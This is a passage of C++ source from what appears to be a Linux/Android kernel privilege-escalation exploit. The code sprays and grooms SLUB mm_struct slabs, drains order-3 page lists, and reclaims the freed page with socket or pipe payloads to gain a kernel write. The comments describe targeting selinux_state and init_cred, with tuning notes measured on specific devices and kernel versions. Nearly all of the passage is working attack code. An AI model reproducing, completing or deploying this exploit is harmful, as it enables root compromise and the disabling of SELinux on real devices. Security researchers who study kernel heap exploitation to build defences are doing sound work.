            const long long t0 = order3_total_free();
            if (t0 < 0) {
                const int32_t sent = drain_send_batch(1024);
                pr_info("[drain] no-counter sent=%d (buddyinfo unreadable; "
                        "probabilistic overshoot)\n", sent);
                return;
            }
            int32_t sent = 0;
            long long t = t0;
            /* Drain to the margin or the cap. Do NOT stop on a batch that
             * merely fails to lower the total: when the total is dominated by
             * MOVABLE order-3 blocks (measured 4,871 total vs 1,800 unmovable
             * on the POCO), the total plateaus while the unmovable list -- the
             * one that must be emptied -- is still being consumed. The cap is
             * what bounds the cost. */
            while (sent < cap && t > margin) {
                const int32_t b = std::min(kBatch, cap - sent);
                const int32_t got = drain_send_batch(b);
                if (got <= 0) break;
                sent += got;
                const long long next = order3_total_free();
                if (next < 0) break;
                t = next;
            }
            pr_info("[drain] sent=%d free3=%lld->%lld margin=%d cap=%d\n", sent,
                    t0, t, margin, cap);
        };

        const char *no_shaping_env = getenv("GHOSTLOCK_LAB_NO_SHAPING");
        if (!(no_shaping_env && no_shaping_env[0] == '1')) {
            SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));
        }

        {
            const auto &cfg = config::runtime_config_snapshot();
            kernel::pin_to_core(static_cast<size_t>(
                    cfg.driver_cpu >= 0 ? cfg.driver_cpu : cfg.main_cpu));
        }
        sched_yield();
        sched_yield();
        sched_yield();
        sched_yield();
        auto close_pre_memfds = [&]() {
            for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
                SYSCHK(close(pre_ctx.memfds[i]));
                pre_ctx.memfds[i] = -1;
            }
        };
        auto close_post_memfds = [&]() {
            for (size_t i = 0; i + 1 < post_ctx.childs.size(); i++) {
                SYSCHK(close(post_ctx.memfds[i]));
                post_ctx.memfds[i] = -1;
            }
        };
        auto close_shaping_sockets = [&]() {
            SYSCHK(close(pcp_shaping_sv[0]));
            SYSCHK(close(pcp_shaping_sv[1]));
        };
        /* Reap the snitch child's memfd: closing it is what drops the
         * mm_struct reference the spray depends on (the previous SYSCHK_pr
         * expansion dropped the close call). Lab order: with
         * GHOSTLOCK_LAB_LEAK_FIRST=1 the leak closes before the spray closes,
         * so the slab is already empty when their freezes drain the per-CPU
         * partial list and the drain itself discards it; the default order
         * leaves it on the node partial list (33 free objects) until this
         * close, where concurrent mm allocations can take it first. */
        const char *leak_first_env = getenv("GHOSTLOCK_LAB_LEAK_FIRST");
        const bool lab_leak_first = leak_first_env && leak_first_env[0] == '1';
        const char *leak_early_env = getenv("GHOSTLOCK_LAB_LEAK_EARLY");
        const bool lab_leak_early = leak_early_env && leak_early_env[0] == '1';
        auto close_leak_memfd = [&]() {
            const int32_t leak_fd = session::g_exploit_session.heap.leak_memfd.release();
            if (close(leak_fd) != 0) {
                pr_error("SYSCHK(close(memfd_leak)): %m\n");
            }
            session::g_exploit_session.heap.leak_memfd.reset();
        };
        /* Lab lever (2026-12-02): the reference closes ONE memfd per spray
         * slab, so each slab loses one object and its other 33 stay allocated
         * (the memfd pins the mm). That is why the "2,210 killed" spray freed
         * only ~65 objects and discarded nothing; the 2,000-kill dominance
         * test, which discarded 47 slabs, used children with no memfd.
         * GHOSTLOCK_LAB_SPRAY_FREE_SLABS=<n> closes every memfd of the first n
         * slabs; "all" frees the whole spray; "partial" leaves one object per
         * slab. Default keeps the reference pattern. */
        size_t spray_free_objs = 0;
        bool spray_free_partial = false;
        if (const char *v = getenv("GHOSTLOCK_LAB_SPRAY_FREE_SLABS")) {
            if (v[0] == 'a') {
                spray_free_objs = spray_ctx.childs.size();
            } else if (v[0] == 'p') {
                spray_free_partial = true;
            } else {
                const int n = atoi(v);
                if (n > 0 && n <= 128) {
                    spray_free_objs = static_cast<size_t>(n) * mm_objs_per_slab;
                }
            }
        }
        /* Lab lever (2026-12-03, 6.6): the direct-discard arm's gate. Measured
         * on 6.6.66: the leak slab is on the node partial list with inuse=1,
         * frozen=0, but __slab_free skips the slab_empty branch because
         * n->nr_partial (4) < s->min_partial (5); the emptied slab is left on
         * the partial list, never freed to the buddy (no mm_page_free for its
         * block) and the reclaim sends allocate other order-3 blocks. Emptied
         * slabs discard down to that floor, so nr_partial sits at 4-5; the last
         * operation before the leak close must be a partial-slab ADDITION.
         * This reserves a tail of the (killed) spray pool -- their memfds pin
         * the freed mms -- and frees ONE object in each of several full
         * reserved slabs just before the drain: every such free freezes its
         * slab, and once the per-CPU chain reaches cpu_partial_slabs the next
         * freeze drains it, adding the non-empty slabs to the node list.
         * Indices mm_objs_per_slab apart are always in distinct slabs, and an
         * index one group into the reservation is always in a slab wholly
         * inside it (hence full). */
        size_t spray_anchor_reserve = 0;
        int spray_anchor_count = 5;
        if (const char *v = getenv("GHOSTLOCK_LAB_SPRAY_ANCHORS")) {
            const int n = atoi(v);
            if (n > 0 && n <= 16) {
                spray_anchor_reserve = static_cast<size_t>(n) * mm_objs_per_slab;
            }
        }
        if (const char *v = getenv("GHOSTLOCK_LAB_SPRAY_ANCHOR_COUNT")) {
            const int n = atoi(v);
            if (n >= 0 && n <= 12) spray_anchor_count = n;
        }
        /* The late order (2026-12-02): the per-CPU partial list discards its
         * OLDEST empty slab first, so a leak slab frozen early is buried under
         * the rest of the drain. Freezing the pre+leak slab just before the
         * drain instead makes it the drain's NEWEST empty slab, discarded last
         * and therefore the newest order-3 free -- the block the next frag
         * allocation takes. Sequence: shaping close (its order-3 page lands
         * below), 13 spray slabs (cpu_partial freezes), pre + leak (empty the
         * leaked slab, pobjects 14), then the rest of the spray -- the first
         * freeze of that tail drains [pre, spray x13] and discards pre last.
         * GHOSTLOCK_LAB_LATE_SPRAY_SLABS tunes the pre-drain freeze count. */
        const char *late_env = getenv("GHOSTLOCK_LAB_LEAK_LATE");
        const bool lab_leak_late = late_env && late_env[0] == '1';
        auto free_spray_range = [&](size_t begin, size_t end) {
            if (end > spray_ctx.childs.size()) end = spray_ctx.childs.size();
            for (size_t i = begin; i < end; i++) {
                const bool free_this =
                        lab_leak_late
                            ? true
                            : spray_free_partial
                                  ? i % mm_objs_per_slab != mm_objs_per_slab - 1
                                  : spray_free_objs != 0
                                        ? i < spray_free_objs
                                        : i % mm_objs_per_slab == 0;
                if (!free_this) continue;
                SYSCHK(close(spray_ctx.memfds[i]));
                spray_ctx.memfds[i] = -1;
            }
        };
        if (lab_leak_late) {
            size_t trigger_slabs = 13;
            if (const char *v = getenv("GHOSTLOCK_LAB_LATE_SPRAY_SLABS")) {
                const int n = atoi(v);
                if (n > 0 && n <= 64) trigger_slabs = static_cast<size_t>(n);
            }
            const size_t trigger_objs = trigger_slabs * mm_objs_per_slab;
            pr_info("[spray] late order: shaping, %zu spray slabs, pre+post, leak, tail +%lldms\n",
                    trigger_slabs, ms_since(&t_spray));
            close_shaping_sockets();
            free_spray_range(0, trigger_objs);
            /* The leak child is cloned just before the post children, so its
             * slab is usually shared with them (sometimes with the pre tail).
             * Closing both here leaves one object in the leak's slab, and the
             * leak close empties it. */
            close_pre_memfds();
            close_post_memfds();
            drain_order3_lists();
            close_leak_memfd();
            free_spray_range(trigger_objs, spray_ctx.childs.size());
        } else {
            close_pre_memfds();
            close_post_memfds();
            if (lab_leak_first) {
                drain_order3_lists();
                close_leak_memfd();
            }
            free_spray_range(0, spray_ctx.childs.size() -
                                    std::min(spray_anchor_reserve,
                                             spray_ctx.childs.size()));
            /* Free the prepare pool too (2026-12-02): the leaked child's slab
             * is often shared with the spray tail or the prepare pool, and its
             * last free is the leak memfd itself. Freeing all other members
             * before the leak close lets the leak close empty the slab; the
             * per-CPU drains the extra freezes cause move the still-partial
             * leak slab to the node list, where the leak close direct-discards
             * it -- as the LAST order-3 free, on top of the free list. */
            const char *free_prep_env = getenv("GHOSTLOCK_LAB_FREE_PREPARE");
            if (free_prep_env && free_prep_env[0] == '1') {
                pr_info("[spray] freeing prepare pool (%zu) before the leak\n",
                        prepare_ctx.childs.size());
                /* GHOSTLOCK_LAB_KEEP_PARTIAL_SLABS leaves one object in each of
                 * the first n prepare slabs. Those slabs are partial, so the
                 * per-CPU drains move them to the node partial list and
                 * n->nr_partial stays >= min_partial (5) at the leak close --
                 * which is what makes __slab_free take its direct-discard arm
                 * for the emptied leak slab instead of re-adding it. */
                size_t keep_partial_objs = 0;
                if (const char *k = getenv("GHOSTLOCK_LAB_KEEP_PARTIAL_SLABS")) {
                    const int n = atoi(k);
                    /* The freeze count must exceed the image's cpu_partial
                     * (13 on 5.10, 24 on the sampled 6.1/6.6): the lever is
                     * lab-only, so allow the larger counts the other families
                     * need. */
                    if (n > 0 && n <= 64) {
                        keep_partial_objs = static_cast<size_t>(n) * mm_objs_per_slab;
                    }
                }
                if (keep_partial_objs) {
                    pr_info("[spray] keeping %zu prepare objects as partial slabs\n",
                            keep_partial_objs / mm_objs_per_slab);
                }
                for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                    if (i < keep_partial_objs &&
                        i % mm_objs_per_slab == mm_objs_per_slab - 1) {
                        continue;
                    }
                    SYSCHK(close(prepare_ctx.memfds[i]));
                    prepare_ctx.memfds[i] = -1;
                }
                /* Also the post guard object the reference keeps pinned: it
                 * may be the one foreign member that keeps the leak slab from
                 * emptying. */
                for (size_t i = 0; i < post_ctx.childs.size(); i++) {
                    if (post_ctx.memfds[i] > 0) {
                        SYSCHK(close(post_ctx.memfds[i]));
                        post_ctx.memfds[i] = -1;
                    }
                }
            }
            /* Lab order: close the leak right after the spray closes (their
             * freezes have drained the per-CPU partial list, so the slab is on
             * the node list and this close discards it in the same syscall),
             * before the shaping close and the yields give foreign tasks a
             * window. */
            if (lab_leak_early && !lab_leak_first) {
                drain_order3_lists();
                close_leak_memfd();
            }
            close_shaping_sockets();
        }
        sched_yield();
        sched_yield();
        sched_yield();
        sched_yield();
        if (!lab_leak_late && !lab_leak_first && !lab_leak_early) {
            /* Spray anchors (see the lever above): free one object in each of
             * several full reserved spray slabs after every other free has
             * settled, so the per-CPU chain flushes add non-empty slabs to the
             * node list and n->nr_partial is above min_partial when the leak
             * close frees its last object. The trailing yields execute the
             * closes' deferred fputs before the drain. */
            if (spray_anchor_reserve != 0) {
                const size_t base =
                        spray_ctx.childs.size() -
                        std::min(spray_anchor_reserve, spray_ctx.childs.size());
                int freed_anchors = 0;
                for (int j = 0; j < spray_anchor_count; j++) {
                    const size_t idx = base + static_cast<size_t>(j + 1) *
                                                  mm_objs_per_slab;
                    if (idx >= spray_ctx.childs.size()) break;
                    if (spray_ctx.memfds[idx] > 0) {
                        SYSCHK(close(spray_ctx.memfds[idx]));
                        spray_ctx.memfds[idx] = -1;
                        freed_anchors++;
                    }
                }
                pr_info("[spray] spray anchors: reserved=%zu freed=%d base=%zu\n",
                        spray_anchor_reserve, freed_anchors, base);
                sched_yield();
                sched_yield();
            }
            drain_order3_lists();
            close_leak_memfd();
        }
        int32_t reclaim_sends = static_cast<int32_t>(kernel::SKB_RECLAIM_SENDS);
        const char *reclaim_env = getenv("GHOSTLOCK_LAB_RECLAIM_SENDS");
        if (reclaim_env) {
            const int requested = atoi(reclaim_env);
            if (requested > 0 && requested <= 64) reclaim_sends = requested;
        }
        /* Lab alternative vehicle (2026-12-02): pipe pages are order-0,
         * GFP_HIGHUSER (unmovable, the freed slab's migratetype) and each 4 KiB
         * page is user data, so a page ANYWHERE inside the block that contains
         * the slab carries the payload. The skb frag instead requires the block
         * START to be the slab. The pipe stays open (the parked child holds it)
         * so the page cannot be reused. */
        int lab_pipe_pages = 0;
        if (const char *v = getenv("GHOSTLOCK_LAB_PIPE_PAGES")) {
            const int requested = atoi(v);
            if (requested > 0 && requested <= 4096) lab_pipe_pages = requested;
        }
        if (lab_pipe_pages > 0) {
            int pipe_fd[2] = {-1, -1};
            if (pipe2(pipe_fd, O_NONBLOCK) == 0) {
                (void) fcntl(pipe_fd[1], F_SETPIPE_SZ, lab_pipe_pages * 4096);
                int filled = 0;
                const unsigned char *page_payload = skb_buf() + 0xE80;
                for (int i = 0; i < lab_pipe_pages; i++) {
                    const ssize_t wrote = write(pipe_fd[1], page_payload, 0x1000);
                    if (wrote != 0x1000) break;
                    filled++;
                }
                pr_info("[lab] pipe pages written=%d of %d\n", filled, lab_pipe_pages);
            } else {
                pr_warning("[lab] pipe2 failed errno=%d\n", errno);
            }
        } else {
            for (int32_t i = 0; i < reclaim_sends; i++) {
                errno = 0;
                ssize_t sent = sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT);
                if (sent <= 0) {
                    break;
                }
            }
            /* Lab lever (2026-12-11): on the POCO the freed unmovable
             * order-3 block is left free while the vehicle's allocations take
             * other blocks (the unmovable order-3 supply is tiny and ambient
             * frees keep adding entries ahead of ours). Retry the payload send
             * in fresh, spaced socketpairs; every pair stays open so a later
             * round's frag still holds the block if it wins. Lab-only: the
             * product path (no lever) keeps the single send burst. */
            int32_t lab_reclaim_rounds = 0;
            if (const char *v = getenv("GHOSTLOCK_LAB_RECLAIM_ROUNDS")) {
                const int n = atoi(v);
                if (n > 0 && n <= 64) lab_reclaim_rounds = n;
            }
            for (int32_t round = 0; round < lab_reclaim_rounds; round++) {
                struct timespec settle = {0, 1000000};
                (void) nanosleep(&settle, nullptr);
                std::array<int32_t, 2> retry_sv{-1, -1};
                if (socketpair(AF_UNIX, SOCK_STREAM, 0, retry_sv.data()) != 0) {
                    break;
                }
                int32_t retry_sndbuf = 1 << 20;
                setsockopt(retry_sv[0], SOL_SOCKET, SO_SNDBUF, &retry_sndbuf,
                           sizeof(retry_sndbuf));
                const int32_t retry_flags = fcntl(retry_sv[0], F_GETFL, 0);
                if (retry_flags >= 0) {
                    fcntl(retry_sv[0], F_SETFL, retry_flags | O_NONBLOCK);
                }
                int32_t retry_sent = 0;
                for (int32_t i = 0; i < reclaim_sends; i++) {
                    errno = 0;
                    if (sendmsg(retry_sv[0], &msg, MSG_DONTWAIT) <= 0) break;
                    retry_sent++;
                }
                pr_info("[lab] reclaim retry round=%d sent=%d\n", round,
                        retry_sent);
                if (lab_watch_on && lab_watch.hits() > 0) break;
            }
        }
        if (lab_watch_on) {
            const uint64_t lab_hits = lab_watch.hits();
            pr_info("[lab] page watch hits=%llu base=0x%zx\n",
                    static_cast<unsigned long long>(lab_hits),
                    static_cast<size_t>(base));
            lab_watch.disarm();
        }
        /* Lab: is the empty mm slab still on SLUB's partial list? If it is,
         * the next mm allocation takes the object freed last (the leaked one)
         * and dup_mm writes its first words there. If the slab was discarded
         * to the buddy, no mm activity reaches this address. */
        const char *reuse_env = getenv("GHOSTLOCK_LAB_MM_REUSE");
        if (reuse_env && reuse_env[0] != '0') {
            LabPageWatch reuse;
            if (reuse.arm(leaked, 8)) {
                int forks = atoi(reuse_env);
                if (forks <= 0) forks = 1;
                if (forks > 512) forks = 512;
                pr_info("[lab] mm reuse watch armed at leaked=0x%zx forks=%d\n",
                        static_cast<size_t>(leaked), forks);
                pid_t reuse_children[512] = {};
                int made = 0;
                for (int i = 0; i < forks; i++) {
                    const pid_t child = clone_child();
                    if (child <= 0) break;
                    reuse_children[made++] = child;
                }
                usleep(200000);
                pr_info("[lab] mm reuse hits=%llu made=%d\n",
                        static_cast<unsigned long long>(reuse.hits()), made);
                reuse.disarm();
                for (int i = 0; i < made; i++) {
                    kill_child(reuse_children[i]);
                }
            } else {
                pr_warning("[lab] mm reuse watch failed\n");
            }
        }
        {
            const char *lab_only = getenv("GHOSTLOCK_LAB_WATCH_ONLY");
            if (lab_only && lab_only[0] == '1') {
                /* Lab measurement only: stop before anything touches the
                 * kernel lists, so the same boot can take the next sample. */
                pr_info("[lab] watch-only exit before the route\n");
                _exit(0);
            }
            if (lab_only && lab_only[0] == '2') {
                /* Keep the state (and the trace tail) alive; the driver
                 * captures the trace before killing this process. */
                pr_info("[lab] watch-only park before the route\n");
                for (;;) pause();
            }
        }
        pr_info("[spray] payload ready +%lldms\n", ms_since(&t_spray));
        snitch.reset();
        pr_info("[spray] snitch context released +%lldms\n", ms_since(&t_spray));

        pr_info("[spray] prepare mm fds held (%zu; spray=%zu) +%lldms\n",
                prepare_ctx.childs.size(), spray_ctx.childs.size(),
                ms_since(&t_spray));

        return base;
    }

    bool page_free_run(void) {
        if (g_page_route_forced) return false;
        return route::page_free(session::g_exploit_session.profile);
    }

    const char *page_free_reason(void) {
        return route::page_free_reason(session::g_exploit_session.profile);
    }

    /* Page-free Stage 3: install the write layout the page path derives, with
     * no page behind it. Every page-derived verdict field is zeroed first, so a
     * route that still reads one would fault instead of silently using a stale
     * page; the routes skip their page guards in this mode instead. The layout
     * itself is request-derived and needs no page: W1/W1p carry the scratch
     * alias, W2 carries init_cred, and leaf writes carry target - 8. */
    int32_t prepare_page_free_context(const memory::WriteRequest &request) {
        auto &page = session::g_exploit_session.heap.current;
        page.base = 0;
        page.last_mm_struct = 0;
        page.fake_lock = 0;
        page.fake_w0 = 0;
        page.fake_task = 0;
        page.fake_fops = 0;

        uintptr_t zero_value_override = 0;
        if (!w1_scratch_value(request, &zero_value_override)) return 0;
        if (request.mode == memory::WriteMode::Zero && request.preserve_child &&
            zero_value_override == 0) {
            /* A value-carrying write with no value source: page-free cannot
             * produce it, and the page is gone by contract. */
            pr_error("page-free write has no value source (zero/preserve_child "
                     "without ghostlock.anchor.scratch)\n");
            return 0;
        }
        const memory::PayloadWriteLayout write_layout = memory::payload_write_layout(
            &request, /*page_base=*/0, /*default_fops=*/0, /*credential_fops=*/0,
            session::g_exploit_session.addresses.data_alias(
                session::g_exploit_session.addresses.init_cred_image_addr()),
            zero_value_override);
        page.fake_parent = write_layout.parent;
        page.fake_right = write_layout.right;
        page.fake_left = write_layout.left;
        pr_info("page-free write target=0x%016zx preserve_child=%d value=0x%016zx\n",
                static_cast<size_t>(request.target), request.preserve_child,
                static_cast<size_t>(write_layout.right));
        return 1;
    }

    uintptr_t prepare_good_kernel_page(const memory::WriteRequest &request) {
        uint32_t max_attempts = session::g_exploit_session.profile.heap_prepare_max_attempts();
        struct timespec t_good;
        clock_gettime(CLOCK_MONOTONIC, &t_good);
        struct timespec deadline = t_good;
        uint64_t timeout_ns =
                static_cast<uint64_t>(session::g_exploit_session.profile.heap_prepare_timeout_ms()) * 1000000ULL;
        deadline.tv_sec += static_cast<time_t>(timeout_ns / 1000000000ULL);
        deadline.tv_nsec += static_cast<long>(timeout_ns % 1000000000ULL);
        if (deadline.tv_nsec >= 1000000000L) {
            deadline.tv_sec++;
            deadline.tv_nsec -= 1000000000L;
        }
        for (uint32_t attempt = 1; attempt <= max_attempts; attempt++) {
            uintptr_t base = prepare_kernel_page(&request);
            if (base) {
                memory::PayloadWriteLayout layout = {
                    .parent = (session::g_exploit_session.heap.current.fake_parent),
                    .right = (session::g_exploit_session.heap.current.fake_right),
                    .left = (session::g_exploit_session.heap.current.fake_left),
                    .fops = (session::g_exploit_session.heap.current.fake_fops),
                };
                const uint32_t init_off =
                        session::g_exploit_session.profile.selinux_initialized_offset();
                /* The initialized byte is a `selinux_state` field: the rule is
                 * meaningful only for W1's target. W1p (`init_cred` usage) and
                 * any future zero write elsewhere carry the same request shape
                 * but not that field, so applying it there rejects half the
                 * pages for nothing and pays a respray. A zero W1 target keeps
                 * the old check-everything behaviour (fail closed; a live W1
                 * with target 0 is refused before a spray anyway). */
                const uintptr_t w1_target = session::g_exploit_session.addresses.data_alias(
                    ghostlock::profile::selinux_enforcing());
                const bool initialized_target =
                    w1_target == 0 || request.target == w1_target;
                if (!payload_write_layout_matches_request(&request, &layout)) {
                    pr_warning("payload arm mismatch preserve_child=%d right=%016zx\n",
                               request.preserve_child, layout.right);
                } else if (initialized_target &&
                           !payload_write_layout_accepts_page(&request, &layout, init_off)) {
                    pr_warning("W1 value %016zx (target %016zx) leaves "
                               "selinux_state.initialized (byte %u) even; "
                               "taking another page\n",
                               layout.right, request.target, init_off);
                } else {
                    pr_info("prepare_kernel_page ok attempt=%u +%lldms\n", attempt,
                            ms_since(&t_good));
                    return base;
                }
            }
            struct timespec now;
            clock_gettime(CLOCK_MONOTONIC, &now);
            if (now.tv_sec > deadline.tv_sec ||
                (now.tv_sec == deadline.tv_sec && now.tv_nsec >= deadline.tv_nsec)) {
                pr_warning("prepare_kernel_page timeout after %u attempts\n", attempt);
                break;
            }
            pr_warning("prepare_kernel_page retry %u/%u +%lldms\n", attempt,
                       max_attempts, ms_since(&t_good));
        }
        return 0;
    }

    bool probe_mm_stride(std::size_t sizeof_mm, std::size_t max_rounds) {
        kernelsnitch::StrideVerifier verifier(sizeof_mm);
        const std::size_t max_attempts = max_rounds * 2;
        std::size_t attempts = 0;
        while (verifier.rounds() < max_rounds && !verifier.decided() &&
               attempts < max_attempts) {
            attempts++;
            const uintptr_t base = prepare_kernel_page(nullptr, true);
            if (base == 0) {
                pr_warning("[stride] leak round failed (attempt %zu/%zu)\n",
                           attempts, max_attempts);
                continue;
            }
            const uintptr_t leaked =
                    session::g_exploit_session.heap.current.last_mm_struct;
            /* Mask with the slab size the prepare call used; the leak vote may
             * have corrected it from the previous round. */
            const std::size_t slab_size =
                    session::g_exploit_session.heap.mm_slab_size != 0
                        ? session::g_exploit_session.heap.mm_slab_size
                        : kernel::ORDER3_SIZE;
            const auto offset = static_cast<std::size_t>(
                leaked & (slab_size - 1));
            verifier.add_offset(offset);
            pr_info("[stride] round=%zu offset=0x%zx\n",
                    verifier.rounds(), offset);
        }
        pr_info("[stride] summary rounds=%zu samples=%zu gcd=0x%zx "
                "candidates=%zu decided=%d attempts=%zu\n",
                verifier.rounds(), verifier.samples(), verifier.gcd(),
                verifier.voted_count(), verifier.decided() ? 1 : 0, attempts);
        for (std::size_t i = 0; i < verifier.voted_count(); i++) {
            const kernelsnitch::StrideCandidateVote candidate = verifier.voted(i);
            const std::size_t slab_size =
                    session::g_exploit_session.heap.mm_slab_size != 0
                        ? session::g_exploit_session.heap.mm_slab_size
                        : kernel::ORDER3_SIZE;
            pr_info("[stride] candidate value=%zu votes=%zu/%zu objects=%zu\n",
                    candidate.value, candidate.votes, verifier.samples(),
                    slab_size / candidate.value);
        }
        if (!verifier.any_votes()) {
            pr_warning("[stride] no candidate: no round produced a vote\n");
        }
        return verifier.decided();
    }
} // namespace ghostlock::support
